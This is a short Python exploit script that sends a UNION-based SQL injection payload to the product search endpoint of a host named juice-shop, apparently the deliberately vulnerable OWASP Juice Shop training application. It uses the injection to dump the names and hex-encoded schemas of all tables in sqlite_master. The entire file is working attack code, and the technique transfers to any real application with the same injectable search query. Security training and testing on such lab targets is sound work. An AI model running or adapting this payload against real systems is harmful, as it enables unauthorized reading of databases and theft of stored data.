import requests
import json

url = "http://juice-shop:3000/rest/products/search"

# Payload to extract schema
# We use column 2 for the schema (sql)
payload = "')) UNION SELECT '1', tbl_name, hex(sql), '4', '5', '6', '7', '8', '9' FROM sqlite_master--"
params = {'q': payload}

r = requests.get(url, params=params)
if r.status_code == 200:
    data = r.json()['data']
    found = False
    for item in data:
        if item['id'] == '1': # Our injected rows have id='1'
            table_name = item['name']
            hex_sql = item['description']
            if hex_sql:
                try:
                    sql = bytes.fromhex(hex_sql).decode('utf-8')
                    print(f"Table: {table_name}")
                    print(f"Schema: {sql}")
                    print("-" * 20)
                    found = True
                except:
                    print(f"Could not decode hex for table {table_name}")
    if not found:
        print("No injected data found. Response data:")
        print(json.dumps(data, indent=2))
else:
    print(f"Error: {r.status_code}")
    print(r.text)
